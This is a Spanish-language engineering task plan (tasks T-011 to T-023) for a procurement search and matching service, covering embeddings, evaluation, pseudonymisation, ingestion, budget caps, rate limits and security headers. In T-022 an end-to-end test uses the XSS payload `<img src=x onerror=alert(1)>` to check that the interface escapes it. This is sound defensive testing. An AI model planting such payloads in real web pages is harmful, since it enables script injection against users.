  - [ ] La variante `dense` toma 400 candidatos por Hamming con `SET LOCAL hnsw.ef_search = 400`, reordena por coseno sobre `emb_half` y devuelve 100; `search` rechaza mezclar `model` distintos.
  - [ ] Sin proveedor de embeddings (`RADAR_EMBED_PROVIDER=none`), `variant=dense` responde 503 `UPSTREAM_UNAVAILABLE` y `/v1/contracts?variant=fts` sigue funcionando.
  - [ ] `docs/measurements/T-011-textos.md` registra el número de textos únicos de contratos frente a filas, y el tamaño en disco de vectores e índice.
- **Verificar:** `go test -count=1 ./internal/embed/... ./internal/search/... ./internal/httpapi/... && go test -tags integration -count=1 ./internal/search/...`
- **Fuera de alcance:** fusión y reordenamiento (T-018); contratos similares (T-027).
- **Riesgo → mitigación:** filtros tras el índice dejan menos de 10 resultados → 400 candidatos y prueba con filtro restrictivo.

---
### T-012 · Arnés de evaluación, conjunto `recall` y recall@10 sobre 100.000 textos   tamaño:L  riesgo:ALTO  *medición*  TDD
- **Implementa:** FR-24, FR-25; mide SM-2 (ciclo 1) y R-7 · **Decisión:** ADR-0003, ADR-0007
- **Depende de:** T-011
- **Leer primero:** docs/evaluation-plan.md §1.2, §2, §6 · docs/adr/ADR-0007-evaluacion-por-api-con-instantanea.md
- **Tocar solo:** eval/pyproject.toml, eval/uv.lock, eval/radar_eval/__init__.py, eval/radar_eval/client.py, eval/radar_eval/datasets.py, eval/radar_eval/runs.py, eval/radar_eval/exact_knn.py, eval/radar_eval/recall.py, eval/tests/test_datasets.py, eval/tests/test_runs.py, eval/tests/test_recall.py, eval/datasets/recall/protocol.md, eval/datasets/recall/dataset.json, eval/datasets/recall/queries.jsonl, eval/ablations.yaml, eval/results/results.json, eval/results/runs.jsonl, docs/adr/ADR-0003-embeddings-y-cuantizacion.md, docs/adr/README.md, .github/workflows/ci.yml
- **NO tocar:** internal/** (el arnés no importa código Go ni abre conexiones a la base)
- **Interfaces:**
  - *Produce:* `python -m radar_eval.datasets check <conjunto> [--require-complete]` · `radar_eval.runs.register(dataset, split, variants, reason) -> None` (lanza error en la cuarta ejecución de prueba) · `python -m radar_eval.recall --dataset recall --split <dev|test> --corpus <100k|full> [--record] [--min <x>]` · `eval/ablations.yaml` con filas `id`, `variant`, `datasets`, `where`
- **Hecho cuando:**
  - [x] Proyecto `uv` con ruff, mypy estricto, pytest e hypothesis; trabajos `lint` y `unit` de CI ejecutan sus comandos.
  - [x] `datasets check` falla si falta `protocol.md`, si `dataset.json` no declara instantánea y particiones, o si una consulta está en dos particiones.
  - [x] `test_runs.py`: la cuarta ejecución de prueba de un conjunto se rechaza.
  - [ ] Conjunto `recall` con 900 textos fuera del corpus de 100.000 y 100 consultas cortas, semilla fija, partición 200/800, protocolo escrito.
  - [x] `exact_knn` calcula los 10 vecinos exactos desde el archivo de `--dump-full`; `recall` consulta `GET /v1/contracts?variant=dense` y compara por `text_id`.
  - [ ] Recall@10 de `dense`, `dense_bin_only` y `dense_half_hnsw` en desarrollo y una ejecución de prueba de `dense`, registrados en `results.json` y `runs.jsonl`, con desglose por longitud de consulta.
  - [ ] ADR-0003 actualizada con el resultado y la decisión de dimensión (256 o alternativa A/B/C); índice de ADR al día.
- **Verificar:** `uv run --project eval pytest eval/tests -q && uv run --project eval python -m radar_eval.datasets check recall && jq -e '[.rows[] | select(.dataset=="recall" and .split=="test")] | length >= 1' eval/results/results.json`
- **Fuera de alcance:** instantánea publicada `recall-100k` (T-015); corpus completo (T-027).
- **Riesgo → mitigación:** R-7 (recall < 0,95) → se prueban las alternativas A, B y C de ADR-0003 en desarrollo antes de cerrar M1, y se publica el resultado aunque no alcance.

*Punto de control M1: decisión de representación tomada con datos; nada posterior se construye sobre un supuesto de vectores sin medir.*

---

## M2 — Fundacional: privacidad, ingesta y estado (ciclo 1, semanas 5-6)

Ninguna tarea de M3 en adelante empieza antes de cerrar este hito.

- [ ] T-013 Clasificación y seudonimización
- [ ] T-014 Ingesta completa de contratos
- [ ] T-015 Porción pública e instantáneas
- [ ] T-016 Estado del servicio y canal de contacto

---
### T-013 · Clasificación de persona y seudonimización con prueba centinela   tamaño:M  riesgo:ALTO  TDD  *medición*
- **Implementa:** FR-2, FR-3; mide A-8 · **Decisión:** ADR-0004
- **Depende de:** T-004
- **Leer primero:** docs/adr/ADR-0004-privacidad-por-construccion.md · docs/data-sources.md §3 y §4 · docs/security-baseline.md §5.1
- **Tocar solo:** internal/ingest/privacy.go, internal/ingest/privacy_test.go, internal/ingest/testdata/sentinel_page.json, internal/ingest/allowlist.go, internal/ingest/tenders.go, internal/catalog/supplier.go, migrations/0004_supplier.sql, internal/platform/config.go, .env.example, cmd/radar/main.go, docs/measurements/T-013-nit.md
- **NO tocar:** internal/search/**, internal/httpapi/**
- **Interfaces:**
  - *Produce:* `catalog.SupplierKind` con `catalog.KindLegal`, `catalog.KindNatural` · `catalog.Supplier{SupplierID string; Kind catalog.SupplierKind; DocKey string; Name *string; IsSME *bool; Department *string}` · `(*catalog.Store).UpsertSuppliers(ctx context.Context, ss []catalog.Supplier) (catalog.UpsertStats, error)` · `ingest.NormalizeDoc(s string) string` · `ingest.ClassifySupplier(docType, docNumber string) catalog.SupplierKind` · `ingest.Pseudonymize(key []byte, label, docType, docNumber string) string` · `ingest.RepID(key []byte, docNumber string) (string, bool)` · campo `platform.Config.PseudonymKey []byte` (32 bytes, solo exigido por `ingest`)
- **Hecho cuando:**
  - [x] `0004` crea `supplier` según architecture.md §6 y añade `tender.awarded_supplier_id text NULL`.
  - [x] Tabla de casos de `ClassifySupplier` (NIT de 9 dígitos con 8 o 9, con y sin dígito de verificación, con puntos; cédula; tipo vacío; "No Definido"; NIT de 10 dígitos) y propiedad: todo documento que no cumple la regla es `KindNatural`.
  - [x] `Pseudonymize` es determinista, produce 64 hexadecimales y difiere entre las etiquetas `"nat"` y `"rep"`; `RepID` devuelve `false` para `0`, `No Definido` y menos de 5 dígitos.
  - [x] `Allowlist(DatasetTenders)` incluye ya `nit_del_proveedor_adjudicado` y `nombre_del_proveedor`; el adjudicado se transforma y se guarda en `supplier` y en `tender.awarded_supplier_id`.
  - [x] `TestSentinel`: una página con el documento `1012345678` y su nombre, ingerida, deja cero apariciones en todas las columnas de texto de la base, en `RADAR_RAW_DIR` y en la salida de registros capturada.
  - [ ] `radar ingest classify-sample --n 200` muestra en pantalla (sin escribir en disco) 200 proveedores clasificados como jurídicos con su nombre; la revisión manual y la tasa de error quedan en `docs/measurements/T-013-nit.md` con la línea `A-8: verdadero|falso`.
  - [x] `serve` arranca sin `RADAR_PSEUDONYM_KEY`; `ingest` termina con error si falta o no tiene 32 bytes (salvo `--from-raw`, que no llama a la API y no la usa: Q-41).
- **Verificar:** `go test -count=1 ./internal/ingest/ -run 'TestClassify|TestPseudonymize|TestRepID|TestSentinel|TestAllowlist' && go test -tags integration -count=1 ./internal/ingest/... && grep -q 'A-8:' docs/measurements/T-013-nit.md`
- **Fuera de alcance:** representantes legales y contratos (T-014); lista de supresión (T-019).
- **Riesgo → mitigación:** A-8 falla → la regla se endurece (lista de exclusión por prefijo o tipo) y se repite la muestra antes de T-014.

---
### T-014 · Ingesta completa de contratos y cobertura de la unión con procesos   tamaño:L  riesgo:ALTO  *medición*
- **Implementa:** FR-1, FR-2, FR-3; mide A-7 · **Decisión:** ADR-0004
- **Depende de:** T-013, T-011
- **Leer primero:** docs/data-sources.md §2 (identificadores) y §4 · docs/architecture.md §6 · docs/prd.md (casos de borde)
- **Tocar solo:** migrations/0005_contracts.sql, internal/ingest/contracts.go, internal/ingest/contracts_test.go, internal/catalog/contract.go, internal/catalog/supplier.go, internal/catalog/privacy_integration_test.go, docs/measurements/T-014-union.md
- **NO tocar:** internal/search/** (salvo `Indexer.Sync`, que solo se invoca), internal/httpapi/**
- **Interfaces:**
  - *Produce:* `catalog.Contract` (campos del diagrama) · `catalog.LegalRep{RepID string; Name string}` · `(*catalog.Store).UpsertContracts(ctx, cs []catalog.Contract) (catalog.UpsertStats, error)` · `(*catalog.Store).UpsertLegalReps(ctx, rs []catalog.LegalRep, links []catalog.SupplierRep) error` · `catalog.SupplierRep{SupplierID, RepID string; SeenAt time.Time}`
- **Hecho cuando:**
  - [x] `0005` crea `contract`, `legal_rep` y `supplier_rep` según architecture.md §6.
  - [x] `radar ingest --dataset contracts` usa `Allowlist(DatasetContracts)` completa, transforma proveedor y representante, escribe archivos crudos transformados y es idempotente.
  - [x] Representantes solo para personas jurídicas; identificadores de relleno no generan filas.
  - [x] Contratos cuyo proceso no existe se conservan y se cuentan en el `ingest.Report` como `orphan_contracts`.
  - [x] `TestPrivacyInvariants`: ninguna columna de la base coincide con un nombre de la lista prohibida de data-sources.md §3; ningún `supplier` con `kind = 'natural'` tiene `name`; todo `doc_key` natural tiene 64 hexadecimales.
  - [ ] Ingesta completa de procesos y contratos en el laboratorio; `docs/measurements/T-014-union.md` registra la cobertura de `contract.portfolio_id = tender.portfolio_id` con la línea `A-7: verdadero|falso` y, si es falso, la cobertura de la llave alternativa probada.
- **Verificar:** `go test -count=1 ./internal/ingest/... && go test -tags integration -count=1 ./internal/catalog/... ./internal/ingest/... && grep -q 'A-7:' docs/measurements/T-014-union.md`
- **Fuera de alcance:** ofertas y registro de proveedores (T-028).
- **Riesgo → mitigación:** la unión no cubre el 90 % → el grafo y las señales de T-029/T-030 se definen sobre la llave que sí cubre, anotado en architecture.md por una tarea nueva.

---
### T-015 · Porción pública, instantáneas y tamaño de la base   tamaño:L  riesgo:MEDIO  *medición*
- **Implementa:** FR-26 (instancia pública) ; mide A-9 y Q-9 · **Decisión:** ADR-0002, ADR-0004, ADR-0007
- **Depende de:** T-014, T-008
- **Leer primero:** docs/architecture.md §3 (dos despliegues) y §6 (dimensionamiento) · docs/adr/ADR-0007-evaluacion-por-api-con-instantanea.md
- **Tocar solo:** internal/snapshot/snapshot.go, internal/snapshot/snapshot_integration_test.go, internal/ingest/contracts.go, cmd/radar/main.go, internal/platform/config.go, .env.example, scripts/check-db-size.sh, .github/workflows/ingest-demo.yml, eval/snapshots.lock, docs/measurements/T-015-porcion.md
- **NO tocar:** internal/search/**, internal/httpapi/**
- **Interfaces:**
  - *Produce:* `snapshot.Scope` con `snapshot.ScopeOpenTenders`, `snapshot.ScopeRecall100k`, `snapshot.ScopePublicSlice` · `snapshot.CreateOptions{At time.Time; Scope snapshot.Scope; Out string; ForDemo bool}` · `snapshot.Manifest{ID string; Scope snapshot.Scope; At time.Time; SHA256 string; Bytes int64}` · `snapshot.Create(ctx context.Context, pool *pgxpool.Pool, o snapshot.CreateOptions) (snapshot.Manifest, error)` · `snapshot.RestoreOptions{ID string; File string}` · `snapshot.Restore(ctx context.Context, dbURL string, o snapshot.RestoreOptions) error` · subcomandos `radar snapshot create|restore` · `RADAR_DEMO_WINDOW_MONTHS` (24)
- **Hecho cuando:**
  - [ ] `radar ingest --profile demo` limita contratos a persona jurídica y a la ventana de `RADAR_DEMO_WINDOW_MONTHS`, y procesos a abiertos más la ventana.
  - [ ] Con `RADAR_SNAPSHOT` definido, `ingest`, `graph` y `alerts` terminan con error.
  - [ ] `TestPublishedDumpHasNoRepNames`: un volcado sin `--for-demo` no contiene ningún `legal_rep.name`; `--for-demo` se niega a escribir dentro de `eval/`.
  - [ ] `Restore` verifica el SHA-256 de `eval/snapshots.lock` antes de restaurar.
  - [ ] Porción pública cargada en Neon con `--for-demo`; `scripts/check-db-size.sh "$RADAR_DEMO_DATABASE_URL" 900` en verde; tamaño y línea `A-9: verdadero|falso` en `docs/measurements/T-015-porcion.md`; si supera 900 MB, se acorta la ventana y se vuelve a medir.
  - [ ] Instantánea `recall-100k` creada, subida como recurso de un lanzamiento y registrada en `eval/snapshots.lock`.
  - [ ] Revisión manual de 200 objetos de la porción: porcentaje con nombres de personas naturales en `docs/measurements/T-015-porcion.md` (Q-9).
  - [ ] `ingest-demo.yml` ingiere contratos con `--profile demo`, ejecuta `radar index` y `radar embed --provider workersai`, y la revisión semanal de tamaño corre en el mismo flujo.
- **Verificar:** `go test -tags integration -count=1 ./internal/snapshot/... && scripts/check-db-size.sh "$RADAR_DEMO_DATABASE_URL" 900 && grep -q 'A-9:' docs/measurements/T-015-porcion.md`
- **Fuera de alcance:** instantáneas `open-tenders` (T-023) y `public-slice` publicada (T-033).
- **Riesgo → mitigación:** `pg_dump` del host y del servidor con versiones distintas → se ejecuta el del contenedor `db`.

---
### T-016 · Estado del servicio: detector de esquema y volumen, `/v1/meta` y canal de contacto   tamaño:M  riesgo:MEDIO  TDD
- **Implementa:** FR-4, FR-5, FR-27
- **Depende de:** T-004, T-008
- **Leer primero:** docs/prd.md FR-4, FR-5, FR-27 · docs/operacion/retiro-de-datos.md · docs/open-questions.md Q-7
- **Tocar solo:** internal/ingest/health.go, internal/ingest/health_test.go, internal/httpapi/meta.go, internal/httpapi/meta_test.go, api/openapi.yaml, web/src/pages/Status.tsx, web/src/components/Footer.tsx, web/src/App.tsx, docs/open-questions.md
- **NO tocar:** internal/socrata/** (salvo `Columns`), migrations/**
- **Interfaces:**
  - *Produce:* `ingest.CheckSchema(allow []string, source []string) error` · `ingest.CheckVolume(rows int, last7 []int) error` · `ingest.ErrSchemaChanged`, `ingest.ErrVolumeDrop` · `GET /v1/meta` con `datasets[]{name, updated_at, status, failure_reason}`, `variants[]`
- **Hecho cuando:**
  - [ ] Antes de descargar, una columna de la lista permitida ausente en los metadatos de la fuente marca la ejecución `failed` con `schema_changed`; columnas nuevas se ignoran.
  - [ ] Dada una ejecución con el 10 % de la mediana de las últimas 7, entonces `failed` con `volume_drop`, los datos anteriores permanecen y `index`, `embed`, `graph` y `alerts` no corren tras ella.
  - [ ] `/v1/meta` devuelve por conjunto la fecha de la última ejecución exitosa (o `"sin datos"`), el estado de la última y las variantes disponibles según la configuración.
  - [ ] El pie de toda página muestra atribución, fecha de actualización y el enlace al canal de contacto y al procedimiento de retiro (FR-27); la página de estado muestra `/v1/meta`.
  - [ ] Q-7 resuelta en open-questions.md con el canal elegido.
- **Verificar:** `go test -count=1 ./internal/ingest/ -run 'TestCheckSchema|TestCheckVolume' && go test -count=1 ./internal/httpapi/ -run TestMeta && pnpm --dir web lint && pnpm --dir web typecheck`
- **Fuera de alcance:** estado del tope de gasto en `/v1/meta` (T-017).
- **Riesgo → mitigación:** falso positivo de volumen en días festivos → la mediana es de 7 ejecuciones y el umbral es 20 %; el reintento manual existe.

---

## M3 — Emparejamiento medido (ciclo 2, semanas 1-5)

- [ ] T-017 Tope de gasto, límite de tasa y cabeceras
- [ ] T-018 Variantes híbrida y con reordenamiento
- [ ] T-019 Lista de supresión
- [ ] T-020 Perfiles con enlace secreto
- [ ] T-021 Coincidencias con razones
- [ ] T-022 Interfaz de perfil y extremo a extremo
- [ ] T-023 Herramienta de etiquetado y pools
- [ ] T-024 Etiquetar `match`
- [ ] T-025 Línea base de SM-1
- [ ] T-026 Variantes de `match` y tabla del ciclo 2

---
### T-017 · Tope de gasto, límite de tasa y cabeceras de seguridad   tamaño:L  riesgo:ALTO  TDD
- **Implementa:** FR-21, FR-22 · **Decisión:** AD-4
- **Depende de:** T-015, T-016
- **Leer primero:** docs/security-baseline.md §8, TH-09, TH-10, TH-12, TH-13, TH-36, AB-1 · docs/architecture.md §9 (modelo de costos)
- **Tocar solo:** migrations/0006_daily_spend.sql, internal/budget/gate.go, internal/budget/gate_test.go, internal/budget/gate_integration_test.go, internal/httpapi/limits.go, internal/httpapi/limits_test.go, internal/httpapi/server.go, internal/httpapi/server_test.go, internal/httpapi/meta.go, internal/platform/config.go, .env.example
- **NO tocar:** internal/search/**, internal/embed/**
- **Interfaces:**
  - *Produce:* `budget.NewGate(pool *pgxpool.Pool, capUSD float64, clock platform.Clock) *budget.Gate` · `(*Gate).Reserve(ctx context.Context, estimateUSD float64) (budget.Reservation, error)` · `(budget.Reservation).Settle(ctx context.Context, actualUSD float64) error` · `(*Gate).Status(ctx context.Context) (budget.Status, error)` · `budget.Status{Day time.Time; SpentUSD, CapUSD float64; Exhausted bool; ResetsAt time.Time}` · `budget.ErrExhausted` · `httpapi.LimitClass` con `LimitSearch` (60/min), `LimitSQL` (20/h), `LimitInvestigation` (5/h)
- **Hecho cuando:**
  - [ ] `Reserve` suma la estimación a `daily_spend.cost_usd` en una sola sentencia condicionada al tope; `Settle` corrige con la diferencia real.
  - [ ] `TestConcurrentReservationsNeverExceedCap`: 50 reservas concurrentes nunca dejan `cost_usd` por encima del tope.
  - [ ] `TestFailsClosedWhenStoreUnavailable`: con la base caída, `Reserve` devuelve `ErrExhausted`.
  - [ ] Límite por IP con `X-RateLimit-Limit`, `X-RateLimit-Remaining` y, al superarlo, 429 `RATE_LIMITED` con `Retry-After` (`TestRateLimit429RetryAfter`, `TestAbuseSearchFlood`).
  - [ ] Toda respuesta lleva CSP `default-src 'self'; img-src 'self'; object-src 'none'; frame-ancestors 'none'`, HSTS, `Referrer-Policy: no-referrer` y `X-Content-Type-Options: nosniff`.
  - [ ] `TestLogRedactsToken`: el parámetro `token` aparece como `[REDACTED]` en los registros; los registros llevan `ip_hash` y nunca la IP.
  - [ ] `/v1/meta` incluye `budget{spent_usd, cap_usd, exhausted, resets_at}`; `.env.example` añade `RADAR_DAILY_BUDGET_USD=0.30`.
- **Verificar:** `go test -count=1 ./internal/budget/... ./internal/httpapi/... && go test -tags integration -count=1 ./internal/budget/...`
- **Fuera de alcance:** cuotas por clave MCP (T-038).
- **Riesgo → mitigación:** carrera en la reserva → una sola sentencia `UPDATE ... WHERE cost_usd + $1 <= $2 RETURNING`; la prueba concurrente lo demuestra.

---
### T-018 · Variantes híbrida (RRF) y con reordenamiento, con degradación   tamaño:L  riesgo:MEDIO  TDD
- **Implementa:** FR-8 · **Decisión:** AD-1, AD-4
- **Depende de:** T-012, T-017
- **Leer primero:** docs/architecture.md §8 (diagrama de búsqueda) y §10 · docs/evaluation-plan.md §4
- **Tocar solo:** internal/search/rrf.go, internal/search/rrf_test.go, internal/search/service.go, internal/search/service_test.go, internal/search/variant.go, internal/embed/rerank.go, internal/embed/rerank_test.go, eval/ablations.yaml, internal/platform/config.go, .env.example
- **NO tocar:** internal/match/**, internal/httpapi/** (salvo que `ParseVariant` ya cubre los valores nuevos)
- **Interfaces:**
  - *Consume:* `budget.Gate.Reserve`, `embed.Embedder`
  - *Produce:* `search.RRF(lists [][]string, k int) []search.Fused` · `search.Fused{TextID string; Score float64; Ranks []int}` · `search.Reranker` interfaz `{ Rerank(ctx context.Context, query string, texts []string) ([]float64, embed.Usage, error) }` · `embed.NewWorkersAIReranker(accountID, apiToken, model string, hc *http.Client) *embed.WorkersAIReranker` · `search.VariantHybrid`, `search.VariantHybridRerank` · `search.NewService(pool *pgxpool.Pool, emb embed.Embedder, rr search.Reranker, gate *budget.Gate, clock platform.Clock) *search.Service`
- **Hecho cuando:**
  - [ ] Propiedades de `RRF` (testing-strategy.md §1).
  - [ ] `hybrid` fusiona 100 de `fts` y 100 de `dense` con k = 60 y devuelve 50; `hybrid_rerank` reordena esos 50 con 3 s de tiempo máximo; al agotarse, conserva el orden de la fusión y `degraded: true`.
  - [ ] Cada llamada con costo pasa por `Reserve`/`Settle`; con el tope agotado, toda variante con costo responde como `fts` con `degraded: true` (`TestBudgetExhaustedFallsBackToFTS`).
  - [ ] La respuesta declara la variante efectiva y los rangos por rama.
  - [ ] Con `RADAR_SNAPSHOT` definido y la cabecera `X-Radar-Eval: 1`, la respuesta incluye `usage{tokens, cost_usd}` (evaluation-plan.md §5); sin reloj fijo la cabecera se ignora.
  - [ ] `TestEveryVariantHasAblationRow` lee `eval/ablations.yaml` y exige una fila por cada `search.Variant`.
  - [ ] `.env.example` añade `RADAR_RERANK_MODEL=@cf/baai/bge-reranker-base`.
- **Verificar:** `go test -count=1 ./internal/search/... ./internal/embed/... && go test -tags integration -count=1 ./internal/search/...`
- **Fuera de alcance:** BM25 (T-026); emparejamiento (T-021).
- **Riesgo → mitigación:** el reordenador no mejora en español → se mide en T-026 y, si no mejora, se desactiva por configuración y se publica.

---
### T-019 · Lista de supresión y comando de retiro   tamaño:M  riesgo:ALTO
- **Implementa:** FR-27 · **Decisión:** ADR-0004 (punto 7)
- **Depende de:** T-014, T-016
- **Leer primero:** docs/operacion/retiro-de-datos.md · docs/adr/ADR-0004-privacidad-por-construccion.md
- **Tocar solo:** migrations/0007_suppression.sql, internal/ingest/suppression.go, internal/ingest/suppression_test.go, internal/ingest/suppression_integration_test.go, internal/ingest/tenders.go, internal/ingest/contracts.go, cmd/radar/main.go
- **NO tocar:** internal/httpapi/**, web/**
- **Interfaces:**
  - *Produce:* `ingest.SuppressionKind` con `SuppressContract`, `SuppressTender` · `ingest.LoadSuppressions(ctx context.Context, pool *pgxpool.Pool) (ingest.SuppressionSet, error)` · `(ingest.SuppressionSet).Has(kind ingest.SuppressionKind, id string) bool` · `ingest.ApplySuppressions(ctx context.Context, pool *pgxpool.Pool, rawDir string) (int, error)` · subcomandos `radar suppress add|apply|list`
- **Hecho cuando:**
  - [ ] `suppression(kind, id, reason, created_at)`; `radar suppress add` es idempotente.
  - [ ] La ingesta no carga registros suprimidos en ejecuciones posteriores.
  - [ ] `radar suppress apply` borra los registros de las tablas, los textos huérfanos de `indexed_text`/`document_text` y las líneas de los archivos crudos, y reporta cuántos borró; repetirlo borra 0.
- **Verificar:** `go test -count=1 ./internal/ingest/ -run TestSuppression && go test -tags integration -count=1 ./internal/ingest/ -run TestSuppression`
- **Fuera de alcance:** supresión de representantes legales (T-028); retiro de recursos de lanzamientos (manual, en el procedimiento).
- **Riesgo → mitigación:** reescribir un archivo crudo a medias → se escribe a un temporal y se renombra.

---
### T-020 · Perfiles con enlace secreto, idempotencia y purga   tamaño:L  riesgo:ALTO
- **Implementa:** FR-10, FR-13 · **Decisión:** architecture.md §6 (idempotencia, retención)
- **Depende de:** T-017
- **Leer primero:** docs/architecture.md §6 (idempotencia) y §7 · docs/security-baseline.md TH-01, TH-14, TH-15, AB-3, AB-4
- **Tocar solo:** migrations/0008_profiles.sql, internal/match/profile.go, internal/match/profile_test.go, internal/match/profile_integration_test.go, internal/httpapi/profiles.go, internal/httpapi/profiles_test.go, internal/httpapi/idempotency.go, internal/httpapi/idempotency_test.go, api/openapi.yaml, cmd/radar/main.go
- **NO tocar:** internal/search/**, web/**
- **Interfaces:**
  - *Consume:* `embed.Embedder`, `budget.Gate`, `platform.Clock`
  - *Produce:* `match.ProfileInput{Description string; UNSPSC []string; Departments []string; ValueMin, ValueMax *float64}` · `match.Profile` (campos de `profile`) · `match.Created{ProfileID uuid.UUID; Token string}` · `match.NewService(pool *pgxpool.Pool, s *search.Service, emb embed.Embedder, gate *budget.Gate, clock platform.Clock) *match.Service` · `(*Service).CreateProfile(ctx context.Context, in match.ProfileInput) (match.Created, error)` · `(*Service).Authorize(ctx context.Context, id uuid.UUID, token string) (match.Profile, error)` · `(*Service).DeleteProfile(ctx context.Context, id uuid.UUID, token string) error` · `match.ErrNotFound`, `match.ErrInvalidProfile` · `match.Purge(ctx context.Context, pool *pgxpool.Pool, now time.Time) (int, error)` · `httpapi.Idempotent(route string, next http.Handler) http.Handler` · subcomando `radar purge`
- **Hecho cuando:**
  - [ ] `0008` crea `profile`, `alert` e `idempotency_key(key uuid, route text, body_hash bytea, response jsonb, created_at, PRIMARY KEY (key, route))`.
  - [ ] `POST /v1/profiles` devuelve 201 con `profile_id` y `token` (32 bytes de `crypto/rand`, base64url) una sola vez; se guarda solo `SHA-256(token)`.
  - [ ] Descripción de menos de 20 caracteres → 400; con correo, teléfono o 6 a 11 dígitos seguidos → 400 `INVALID_ARGUMENT` en `description` (`TestRejectsContactData`).
  - [ ] `TestWrongTokenIs404`: token incorrecto y perfil inexistente dan el mismo 404; el token va en `Authorization: Bearer`.
  - [ ] Misma `Idempotency-Key` y mismo cuerpo → misma respuesta; otro cuerpo → 409 `IDEMPOTENCY_CONFLICT` sin la respuesta original.
  - [ ] `DELETE /v1/profiles/{id}` borra perfil y alertas; la segunda vez, 404.
  - [ ] Sin proveedor de embeddings, el perfil se crea sin vector y las variantes semánticas aparecen como no disponibles (FR-26).
  - [ ] `radar purge` borra claves de más de 24 h y perfiles sin acceso en 180 días con sus alertas.
- **Verificar:** `go test -count=1 ./internal/match/... ./internal/httpapi/... && go test -tags integration -count=1 ./internal/match/...`
- **Fuera de alcance:** coincidencias (T-021); alertas (T-042); interfaz (T-022).
- **Riesgo → mitigación:** diferencia de tiempo entre perfil inexistente y token incorrecto → siempre se calcula el hash y se compara en tiempo constante.

---
### T-021 · Coincidencias con razones y variante `baseline`   tamaño:L  riesgo:MEDIO  TDD
- **Implementa:** FR-11, FR-8 · **Decisión:** AD-1; define la línea base de SM-1
- **Depende de:** T-020, T-018
- **Leer primero:** docs/evaluation-plan.md §3 (definición de `baseline`) · docs/architecture.md §8 (emparejamiento) · docs/prd.md (casos de borde)
- **Tocar solo:** internal/match/reasons.go, internal/match/reasons_test.go, internal/match/matches.go, internal/match/matches_integration_test.go, internal/search/baseline.go, internal/search/variant.go, internal/httpapi/profiles.go, api/openapi.yaml, eval/ablations.yaml
- **NO tocar:** internal/embed/**, web/**
- **Interfaces:**
  - *Produce:* `match.Reason{Kind string /* "shared_terms" | "unspsc_family" | "region" | "value_range" */; Detail string}` · `match.Reasons(p match.Profile, t catalog.Tender, sharedTerms []string) []match.Reason` · `match.Match{Tender catalog.Tender; Score float64; Reasons []match.Reason}` · `(*Service).Matches(ctx context.Context, id uuid.UUID, token string, v search.Variant, limit int) ([]match.Match, search.Variant, error)` · `search.VariantBaseline` · `GET /v1/profiles/{id}/matches?variant=`
- **Hecho cuando:**
  - [ ] Tabla de casos de `Reasons` por tipo de razón; un proceso `UNSPECIFIED` nunca recibe `unspsc_family`.
  - [ ] Toda coincidencia trae al menos una razón; solo procesos abiertos según `Clock`; departamentos y rango de valor del perfil como filtros duros en todas las variantes.
  - [ ] `baseline` sigue la definición exacta de evaluation-plan.md §3.
  - [ ] `dense` sobre procesos abiertos es búsqueda exacta por coseno sobre `emb_half`, sin índice aproximado.
  - [ ] La respuesta declara la variante efectiva y cada coincidencia trae el enlace oficial.
- **Verificar:** `go test -count=1 ./internal/match/ -run 'TestReasons|TestMatches' && go test -tags integration -count=1 ./internal/match/...`
- **Fuera de alcance:** alertas (T-042).
- **Riesgo → mitigación:** `baseline` implementada distinta de su definición publicada → la prueba de integración usa tres casos construidos a mano a partir del texto de evaluation-plan.md §3.

*Punto de control: US-1 y US-2 funcionan por la API.*

---
### T-022 · Interfaz de perfil y coincidencias, con pruebas de extremo a extremo   tamaño:M  riesgo:MEDIO
- **Implementa:** FR-10, FR-11, FR-13 · US-1, US-2
- **Depende de:** T-021
- **Leer primero:** docs/prd.md (flujo "Emparejar") · docs/quality-baseline.md §1 (TypeScript, accesibilidad)
- **Tocar solo:** web/src/pages/Profile.tsx, web/src/pages/Matches.tsx, web/src/api.ts, web/src/i18n/es.ts, web/playwright.config.ts, web/e2e/search.spec.ts, web/e2e/profile.spec.ts, web/e2e/xss.spec.ts, web/package.json, web/pnpm-lock.yaml, .github/workflows/ci.yml
- **NO tocar:** internal/**
- **Hecho cuando:**
  - [ ] Crear un perfil muestra el enlace secreto una sola vez con la advertencia de guardarlo y el aviso de no escribir datos personales.
  - [ ] La lista de coincidencias muestra título, entidad, valor (`es-CO`, COP), cierre (`America/Bogota`), razones y enlace oficial; botón para eliminar el perfil.
  - [ ] `search.spec.ts` (US-1) y `profile.spec.ts` (US-2) pasan contra compose con la muestra; `@axe-core/playwright` sin violaciones serias ni críticas.
  - [ ] `xss.spec.ts`: el registro sintético con `<img src=x onerror=alert(1)>` se muestra como texto y no ejecuta nada (TH-12).
  - [ ] Trabajo `e2e` en CI en push a `main`.
- **Verificar:** `docker compose -f deploy/compose.yaml up -d --wait --build && pnpm --dir web exec playwright test e2e/search.spec.ts e2e/profile.spec.ts e2e/xss.spec.ts`
- **Fuera de alcance:** feed de alertas (T-042).
- **Riesgo → mitigación:** pruebas inestables por tiempo → esperas explícitas por elemento, sin pausas fijas.

*Punto de control: US-1 y US-2 funcionan y se prueban por sí solas en la interfaz.*

---
### T-023 · Herramienta de etiquetado, protocolo de `match`, instantánea y pools   tamaño:L  riesgo:ALTO  TDD
- **Implementa:** FR-25 · **Decisión:** ADR-0007
- **Depende de:** T-021
- **Leer primero:** docs/evaluation-plan.md §1.1 y §6 · docs/adr/ADR-0007-evaluacion-por-api-con-instantanea.md
- **Tocar solo:** eval/radar_eval/label.py, eval/radar_eval/pool.py, eval/tests/test_label.py, eval/tests/test_pool.py, eval/datasets/match/protocol.md, eval/datasets/match/dataset.json, eval/datasets/match/profiles.jsonl, eval/datasets/match/pools.jsonl, eval/snapshots.lock
- **NO tocar:** internal/**, eval/results/**
- **Interfaces:**
  - *Produce:* `python -m radar_eval.pool --dataset match --depth 20 --variants baseline,fts,dense,hybrid,hybrid_rerank` · `python -m radar_eval.label --dataset match` (escribe `qrels.jsonl` de forma incremental)
- **Hecho cuando:**
  - [ ] Instantánea `open-tenders` creada con `radar snapshot create --scope open-tenders`, publicada y registrada; `dataset.json` declara `snapshot` y `snapshot_at`.
  - [ ] 60 perfiles escritos según el protocolo (sin texto de modelos de lenguaje), con códigos, departamento y rango de valor.
  - [ ] El pool se construye por la API contra el servicio con `RADAR_SNAPSHOT` y guarda la unión de los 20 primeros de cada variante.
  - [ ] La herramienta oculta variante y posición, baraja, usa `0/1/2/s/u`, guarda tiempo por juicio y continúa donde quedó (`test_label.py`).
- **Verificar:** `uv run --project eval pytest eval/tests/test_label.py eval/tests/test_pool.py -q && uv run --project eval python -m radar_eval.datasets check match`
